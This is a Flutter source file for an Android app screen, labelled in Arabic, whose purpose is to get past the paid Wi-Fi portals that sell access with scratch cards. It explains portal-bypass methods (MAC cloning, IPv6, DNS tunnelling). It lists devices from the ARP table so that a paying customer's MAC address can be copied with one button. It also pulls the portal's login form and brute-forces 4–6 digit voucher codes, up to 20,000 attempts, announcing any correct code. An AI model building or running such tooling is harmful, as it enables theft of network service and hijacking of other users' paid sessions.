import 'dart:async';

import 'package:flutter/material.dart';
import 'package:flutter/services.dart';

import '../portal.dart';
import '../root.dart';
import '../ui.dart';

class PortalScreen extends StatefulWidget {
  const PortalScreen({super.key});

  @override
  State<PortalScreen> createState() => _PortalScreenState();
}

class _PortalScreenState extends State<PortalScreen> {
  // التشخيص
  PortalCheck? _check;
  bool _checking = false;
  Map<String, String> _wifi = <String, String>{};

  // MAC
  bool? _rootOk;
  String _iface = '';
  String _currentMac = '';
  final TextEditingController _macCtrl = TextEditingController();
  List<ArpEntry> _arp = <ArpEntry>[];
  bool _macBusy = false;

  // الأكواد
  final TextEditingController _urlCtrl = TextEditingController();
  List<PortalForm> _forms = <PortalForm>[];
  int _formIndex = 0;
  String? _codeField;
  int _digits = 4;
  bool _pinBusy = false;
  final List<PinAttempt> _attempts = <PinAttempt>[];
  PinTester? _tester;
  bool _pinStopped = false;
  String _pinStatus = '';

  @override
  void initState() {
    super.initState();
    _refreshAll();
  }

  @override
  void dispose() {
    _tester?.stop();
    _macCtrl.dispose();
    _urlCtrl.dispose();
    super.dispose();
  }

  Future<void> _refreshAll() async {
    setState(() => _checking = true);
    final Map<String, String> info = await wifiInfo();
    final PortalCheck res = await Portal.check();
    final bool root = await Root.available(refresh: true);
    final String iface = await NetTools.interfaceName();
    final String mac = await NetTools.currentMac(iface);
    if (!mounted) return;
    setState(() {
      _wifi = info;
      _check = res;
      _rootOk = root;
      _iface = iface;
      _currentMac = mac;
      _checking = false;
      if (_urlCtrl.text.isEmpty && res.portalUrl != null) {
        _urlCtrl.text = res.portalUrl!;
      }
    });
  }

  Future<void> _openPortal() async {
    final String? url = _check?.portalUrl ?? _urlCtrl.text.trim();
    if (url == null || url.isEmpty) return;
    await openExternalUrl(url);
  }

  // ------------------------------------------------------------------ MAC

  Future<void> _applyMac(String mac) async {
    if (mac.isEmpty) return;
    setState(() => _macBusy = true);
    final ShellResult r = await NetTools.setMac(mac);
    final String now = await NetTools.currentMac(_iface);
    if (!mounted) return;
    setState(() {
      _macBusy = false;
      _currentMac = now;
    });
    final bool ok = now.toLowerCase() == mac.toLowerCase();
    ScaffoldMessenger.of(context).showSnackBar(
      SnackBar(
        content: Text(
          ok
              ? 'تم تغيير MAC إلى $now — أعد الاتصال بالشبكة'
              : 'فشل التغيير: ${r.text.isEmpty ? "الجهاز أو الروم يمنع التعديل" : r.text}',
        ),
      ),
    );
  }

  Future<void> _loadArp() async {
    final List<ArpEntry> list = await NetTools.arpTable();
    if (!mounted) return;
    setState(() => _arp = list);
  }

  // ------------------------------------------------------------------ PIN

  Future<void> _loadForms() async {
    final String url = _urlCtrl.text.trim();
    if (url.isEmpty) return;
    setState(() => _pinStatus = 'جاري جلب صفحة البوابة…');
    try {
      final Probe r = await Portal.fetch(url);
      final List<PortalForm> forms = PortalParser.forms(r.body, url);
      if (!mounted) return;
      setState(() {
        _forms = forms;
        _formIndex = 0;
        _codeField = forms.isEmpty ? null : _guessCodeField(forms.first);
        _pinStatus = forms.isEmpty
            ? 'لم أجد نموذج إدخال في الصفحة (قد تكون البوابة تعتمد JavaScript)'
            : 'وجدت ${forms.length} نموذج — اختر الحقل وابدأ';
      });
    } catch (e) {
      if (!mounted) return;
      setState(() => _pinStatus = 'تعذّر جلب الصفحة');
    }
  }

  String? _guessCodeField(PortalForm f) {
    for (final PortalField x in f.fields) {
      final String n = x.name.toLowerCase();
      if (n.contains('code') ||
          n.contains('voucher') ||
          n.contains('pin') ||
          n.contains('card') ||
          n.contains('password') ||
          n.contains('pass')) {
        return x.name;
      }
    }
    for (final PortalField x in f.fields) {
      if (x.type == 'text' || x.type == 'tel' || x.type == 'number') {
        return x.name;
      }
    }
    return f.fields.isEmpty ? null : f.fields.first.name;
  }

  Future<void> _startPins() async {
    if (_forms.isEmpty || _codeField == null || _pinBusy) return;
    final List<String> codes =
        PinTester.numericCodes(_digits, limit: 20000);
    if (codes.isEmpty) return;

    setState(() {
      _pinBusy = true;
      _pinStopped = false;
      _attempts.clear();
      _pinStatus = 'بدأ الفحص — ${codes.length} احتمال';
    });

    final PinTester tester = PinTester(
      form: _forms[_formIndex],
      codeField: _codeField!,
      codes: codes,
      interval: const Duration(milliseconds: 1200),
      onStep: (PinAttempt a, int i, int total) {
        if (!mounted) return;
        setState(() {
          if (a.hit || i % 5 == 0 || i == total) {
            _attempts.insert(0, a);
          }
          _pinStatus = 'محاولة $i / $total — ${a.code}';
        });
      },
    );
    _tester = tester;

    final PinAttempt? hit = await tester.run();
    if (!mounted) return;
    setState(() {
      _pinBusy = false;
      if (_pinStopped) return;
      _pinStatus = hit != null
          ? '✅ الكود الصحيح: ${hit.code}'
          : 'انتهت المحاولات بدون نتيجة';
      if (hit != null) _attempts.insert(0, hit);
    });
    if (hit != null) {
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('تم إيجاد الكود: ${hit.code}')),
      );
    }
  }

  void _stopPins() {
    _pinStopped = true;
    _tester?.stop();
    setState(() {
      _pinBusy = false;
      _pinStatus = 'تم الإيقاف';
    });
  }

  // ------------------------------------------------------------------ UI

  @override
  Widget build(BuildContext context) {
    return DefaultTabController(
      length: 3,
      child: Scaffold(
        appBar: AppBar(
          title: const Text('أدوات الشبكة'),
          bottom: const TabBar(
            indicatorColor: kAccent,
            labelColor: kAccent,
            unselectedLabelColor: Colors.white54,
            tabs: <Widget>[
              Tab(text: 'التشخيص'),
              Tab(text: 'تجاوز البوابة'),
              Tab(text: 'أكواد الكرت'),
            ],
          ),
        ),
        body: Container(
          decoration: const BoxDecoration(
            gradient: LinearGradient(
              begin: Alignment.topCenter,
              end: Alignment.bottomCenter,
              colors: <Color>[Color(0xFF0A1730), Color(0xFF04070F)],
            ),
          ),
          child: TabBarView(
            children: <Widget>[
              _diagnoseTab(),
              _bypassTab(),
              _pinTab(),
            ],
          ),
        ),
      ),
    );
  }

  Widget _diagnoseTab() {
    final PortalCheck? c = _check;
    return ListView(
      padding: const EdgeInsets.all(18),
      children: <Widget>[
        GlassCard(
          borderColor: (c?.hasFreePipe ?? false) ? kAccent : kViolet,
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: <Widget>[
              Row(
                children: <Widget>[
                  Icon(
                    (c?.hasFreePipe ?? false)
                        ? Icons.wifi_rounded
                        : Icons.wifi_off_rounded,
                    color: (c?.hasFreePipe ?? false) ? kAccent : Colors.white54,
                  ),
                  const SizedBox(width: 10),
                  Expanded(
                    child: Text(
                      c == null ? 'جاري الفحص…' : c.title,
                      style: const TextStyle(
                        fontSize: 15,
                        fontWeight: FontWeight.w600,
                      ),
                    ),
                  ),
                  if (_checking)
                    const SizedBox(
                      width: 16,
                      height: 16,
                      child: CircularProgressIndicator(strokeWidth: 2),
                    ),
                ],
              ),
              if (c != null && c.note.isNotEmpty) ...<Widget>[
                const SizedBox(height: 8),
                Text(
                  c.note,
                  style: const TextStyle(fontSize: 11, color: Colors.white38),
                ),
              ],
              if (c != null && c.portalUrl != null) ...<Widget>[
                const SizedBox(height: 10),
                Text(
                  'صفحة الشبكة:\n${c.portalUrl}',
                  style: const TextStyle(fontSize: 11, color: Colors.white54),
                ),
              ],
              if (c != null && c.ipv6Free) ...<Widget>[
                const SizedBox(height: 12),
                Container(
                  padding: const EdgeInsets.all(10),
                  decoration: BoxDecoration(
                    color: kAccent.withOpacity(0.10),
                    borderRadius: BorderRadius.circular(12),
                    border: Border.all(color: kAccent.withOpacity(0.35)),
                  ),
                  child: const Text(
                    'الشبكة تفحص IPv4 فقط — الإنترنت يعمل مجاناً عبر IPv6.\n'
                    'الطريقة: شغّل VPN عبر عنوان IPv6 (WireGuard over IPv6) '
                    'والبوابة لن توقفه لأنها لا ترى IPv6.',
                    style: TextStyle(fontSize: 12, color: kAccent),
                  ),
                ),
              ],
            ],
          ),
        ),
        const SizedBox(height: 14),
        GlassCard(
          child: Column(
            children: <Widget>[
              _row('الشبكة', _wifi['ssid'] ?? '—'),
              _row('BSSID', _wifi['bssid'] ?? '—'),
              _row('IP المحلي', _wifi['ip'] ?? '—'),
              _row('البوابة', _wifi['gateway'] ?? '—'),
              _row('الواجهة', _iface.isEmpty ? '—' : _iface),
              _row('MAC الحالي', _currentMac.isEmpty ? '—' : _currentMac),
              _row('صلاحيات root', _rootOk == null ? '…' : (_rootOk! ? 'متاحة' : 'غير متاحة')),
            ],
          ),
        ),
        const SizedBox(height: 14),
        Row(
          children: <Widget>[
            Expanded(
              child: _btn('إعادة الفحص', Icons.refresh_rounded, _busy(_checking, _refreshAll)),
            ),
            const SizedBox(width: 10),
            Expanded(
              child: _btn('فتح صفحة الشبكة', Icons.open_in_new_rounded, _openPortal),
            ),
          ],
        ),
      ],
    );
  }

  Widget _bypassTab() {
    return ListView(
      padding: const EdgeInsets.all(18),
      children: <Widget>[
        GlassCard(
          borderColor: kViolet,
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: <Widget>[
              const Text(
                'كيف تُخترق بوابة الدفع؟',
                style: TextStyle(fontSize: 15, fontWeight: FontWeight.bold),
              ),
              const SizedBox(height: 8),
              const Text(
                '١) استنساخ MAC: كثير من البوابات تسمح لجهاز دفع مرة واحدة فقط، '
                'ثم تفتح له كل شيء لساعات. خذ MAC جهاز مدفوع واستخدمه.\n'
                '٢) IPv6: البوابة تحجب IPv4 فقط، فتمرّ من IPv6 كاملةً.\n'
                '٣) نفق DNS: البوابة تسمح باستعلامات DNS، فتمرّر كل الترافيك داخلها.\n'
                '٤) أكواد الكرت: كثير من البوابات تقبل أكواد ٤–٦ أرقام بدون أي حماية.',
                style: TextStyle(fontSize: 12, color: Colors.white70, height: 1.6),
              ),
            ],
          ),
        ),
        const SizedBox(height: 14),
        GlassCard(
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: <Widget>[
              const Text(
                'تغيير MAC (يحتاج root)',
                style: TextStyle(fontSize: 14, fontWeight: FontWeight.w600),
              ),
              const SizedBox(height: 6),
              Text(
                _rootOk == true
                    ? 'root متاح — يمكنك التغيير الآن.'
                    : 'بدون root لا يمكن لأي تطبيق أندرويد تغيير MAC. '
                        'إن كان جهازك مروّتاً سيعمل الزر مباشرة.',
                style: const TextStyle(fontSize: 11, color: Colors.white38),
              ),
              const SizedBox(height: 12),
              TextField(
                controller: _macCtrl,
                decoration: const InputDecoration(
                  labelText: 'MAC جديد (اتركه فارغاً لعشوائي)',
                  hintText: 'aa:bb:cc:dd:ee:ff',
                ),
                inputFormatters: <TextInputFormatter>[
                  FilteringTextInputFormatter.allow(RegExp(r'[0-9a-fA-F:]')),
                ],
              ),
              const SizedBox(height: 12),
              Row(
                children: <Widget>[
                  Expanded(
                    child: _btn(
                      'تطبيق',
                      Icons.settings_ethernet_rounded,
                      _macBusy
                          ? null
                          : () => _applyMac(
                                _macCtrl.text.trim().isEmpty
                                    ? NetTools.randomMac()
                                    : _macCtrl.text.trim().toLowerCase(),
                              ),
                    ),
                  ),
                  const SizedBox(width: 10),
                  Expanded(
                    child: _btn(
                      'استعادة الأصلي',
                      Icons.restore_rounded,
                      _currentMac.isEmpty || _macBusy
                          ? null
                          : () => _applyMac(_currentMac),
                    ),
                  ),
                ],
              ),
            ],
          ),
        ),
        const SizedBox(height: 14),
        GlassCard(
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: <Widget>[
              Row(
                children: <Widget>[
                  const Expanded(
                    child: Text(
                      'أجهزة الشبكة (ARP)',
                      style: TextStyle(fontSize: 14, fontWeight: FontWeight.w600),
                    ),
                  ),
                  TextButton(
                    onPressed: _loadArp,
                    child: const Text('تحديث'),
                  ),
                ],
              ),
              if (_arp.isEmpty)
                const Text(
                  'اضغط تحديث لجلب الأجهزة المتصلة — منها تأخذ MAC لجهاز مدفوع.',
                  style: TextStyle(fontSize: 11, color: Colors.white38),
                )
              else
                ..._arp.take(24).map(
                      (ArpEntry e) => ListTile(
                        contentPadding: EdgeInsets.zero,
                        dense: true,
                        title: Text(
                          e.ip,
                          style: const TextStyle(fontSize: 13),
                        ),
                        subtitle: Text(
                          e.mac,
                          style: const TextStyle(fontSize: 11, color: Colors.white38),
                        ),
                        trailing: TextButton(
                          onPressed: () => _applyMac(e.mac),
                          child: const Text('استنساخ'),
                        ),
                      ),
                    ),
            ],
          ),
        ),
      ],
    );
  }

  Widget _pinTab() {
    return ListView(
      padding: const EdgeInsets.all(18),
      children: <Widget>[
        GlassCard(
          child: Column(
            crossAxisAlignment: CrossAxisAlignment.start,
            children: <Widget>[
              TextField(
                controller: _urlCtrl,
                decoration: const InputDecoration(
                  labelText: 'رابط صفحة البوابة',
                  hintText: 'http://...',
                ),
              ),
              const SizedBox(height: 12),
              Row(
                children: <Widget>[
                  Expanded(
                    child: _btn('جلب النموذج', Icons.download_rounded, _loadForms),
                  ),
                  const SizedBox(width: 10),
                  Expanded(
                    child: _btn('فتح الصفحة', Icons.open_in_new_rounded, _openPortal),
                  ),
                ],
              ),
              if (_pinStatus.isNotEmpty) ...<Widget>[
                const SizedBox(height: 10),
                Text(
                  _pinStatus,
                  style: const TextStyle(fontSize: 11, color: Colors.white54),
                ),
              ],
            ],
          ),
        ),
        if (_forms.isNotEmpty) ...<Widget>[
          const SizedBox(height: 14),
          GlassCard(
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: <Widget>[
                const Text(
                  'النموذج',
                  style: TextStyle(fontSize: 13, fontWeight: FontWeight.w600),
                ),
                const SizedBox(height: 6),
                DropdownButton<int>(
                  value: _formIndex,
                  isExpanded: true,
                  dropdownColor: kCard,
                  items: <DropdownMenuItem<int>>[
                    for (int i = 0; i < _forms.length; i++)
                      DropdownMenuItem<int>(
                        value: i,
                        child: Text(
                          _forms[i].label,
                          maxLines: 1,
                          overflow: TextOverflow.ellipsis,
                          style: const TextStyle(fontSize: 11),
                        ),
                      ),
                  ],
                  onChanged: (int? v) {
                    if (v == null) return;
                    setState(() {
                      _formIndex = v;
                      _codeField = _guessCodeField(_forms[v]);
                    });
                  },
                ),
                const SizedBox(height: 8),
                const Text(
                  'حقل الكود',
                  style: TextStyle(fontSize: 12, color: Colors.white54),
                ),
                DropdownButton<String>(
                  value: _codeField,
                  isExpanded: true,
                  dropdownColor: kCard,
                  items: _fieldItems(),
                  onChanged: (String? v) => setState(() => _codeField = v),
                ),
                const SizedBox(height: 10),
                Row(
                  children: <Widget>[
                    const Text('عدد الخانات', style: TextStyle(fontSize: 12)),
                    const SizedBox(width: 12),
                    DropdownButton<int>(
                      value: _digits,
                      dropdownColor: kCard,
                      items: const <DropdownMenuItem<int>>[
                        DropdownMenuItem<int>(value: 4, child: Text('4')),
                        DropdownMenuItem<int>(value: 5, child: Text('5')),
                        DropdownMenuItem<int>(value: 6, child: Text('6')),
                      ],
                      onChanged: (int? v) =>
                          setState(() => _digits = v ?? 4),
                    ),
                    const Spacer(),
                    Text(
                      'حتى ${_digits == 4 ? 10000 : (_digits == 5 ? 20000 : 20000)} محاولة',
                      style: const TextStyle(fontSize: 11, color: Colors.white38),
                    ),
                  ],
                ),
                const SizedBox(height: 12),
                Row(
                  children: <Widget>[
                    Expanded(
                      child: _btn(
                        _pinBusy ? 'جاري الفحص…' : 'ابدأ',
                        Icons.play_arrow_rounded,
                        _pinBusy || _codeField == null ? null : _startPins,
                      ),
                    ),
                    const SizedBox(width: 10),
                    Expanded(
                      child: _btn(
                        'إيقاف',
                        Icons.stop_rounded,
                        _pinBusy ? _stopPins : null,
                      ),
                    ),
                  ],
                ),
              ],
            ),
          ),
        ],
        if (_attempts.isNotEmpty) ...<Widget>[
          const SizedBox(height: 14),
          GlassCard(
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              children: <Widget>[
                const Text(
                  'سجل المحاولات',
                  style: TextStyle(fontSize: 13, fontWeight: FontWeight.w600),
                ),
                const SizedBox(height: 6),
                ..._attempts.take(30).map(
                      (PinAttempt a) => Text(
                        '${a.hit ? "✅" : "•"} ${a.code}  →  ${a.status}'
                        '${a.location == null ? "" : "  ${a.location}"}',
                        style: TextStyle(
                          fontSize: 11,
                          color: a.hit ? kAccent : Colors.white38,
                        ),
                      ),
                    ),
              ],
            ),
          ),
        ],
      ],
    );
  }

  List<DropdownMenuItem<String>> _fieldItems() {
    final Set<String> seen = <String>{};
    final List<DropdownMenuItem<String>> out = <DropdownMenuItem<String>>[];
    if (_forms.isEmpty) return out;
    for (final PortalField f in _forms[_formIndex].fields) {
      if (!seen.add(f.name)) continue;
      out.add(
        DropdownMenuItem<String>(
          value: f.name,
          child: Text(
            '${f.name} (${f.type})',
            maxLines: 1,
            overflow: TextOverflow.ellipsis,
            style: const TextStyle(fontSize: 11),
          ),
        ),
      );
    }
    return out;
  }

  Widget _row(String label, String value) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 6),
      child: Row(
        children: <Widget>[
          SizedBox(
            width: 110,
            child: Text(
              label,
              style: const TextStyle(fontSize: 12, color: Colors.white38),
            ),
          ),
          Expanded(
            child: Text(
              value,
              style: const TextStyle(fontSize: 12),
              maxLines: 2,
              overflow: TextOverflow.ellipsis,
            ),
          ),
        ],
      ),
    );
  }

  Widget _btn(String label, IconData icon, VoidCallback? onTap) {
    final bool enabled = onTap != null;
    return GestureDetector(
      onTap: onTap,
      child: Container(
        padding: const EdgeInsets.symmetric(vertical: 13, horizontal: 10),
        decoration: BoxDecoration(
          color: Colors.white.withOpacity(enabled ? 0.06 : 0.02),
          borderRadius: BorderRadius.circular(14),
          border: Border.all(
            color: Colors.white.withOpacity(enabled ? 0.12 : 0.05),
          ),
        ),
        child: Row(
          mainAxisAlignment: MainAxisAlignment.center,
          children: <Widget>[
            Icon(
              icon,
              size: 17,
              color: enabled ? kAccent : Colors.white24,
            ),
            const SizedBox(width: 7),
            Flexible(
              child: Text(
                label,
                maxLines: 1,
                overflow: TextOverflow.ellipsis,
                style: TextStyle(
                  fontSize: 12,
                  color: enabled ? Colors.white : Colors.white24,
                ),
              ),
            ),
          ],
        ),
      ),
    );
  }
}

VoidCallback? _busy(bool busy, Future<void> Function() fn) {
  if (busy) return null;
  return () {
    fn();
  };
}
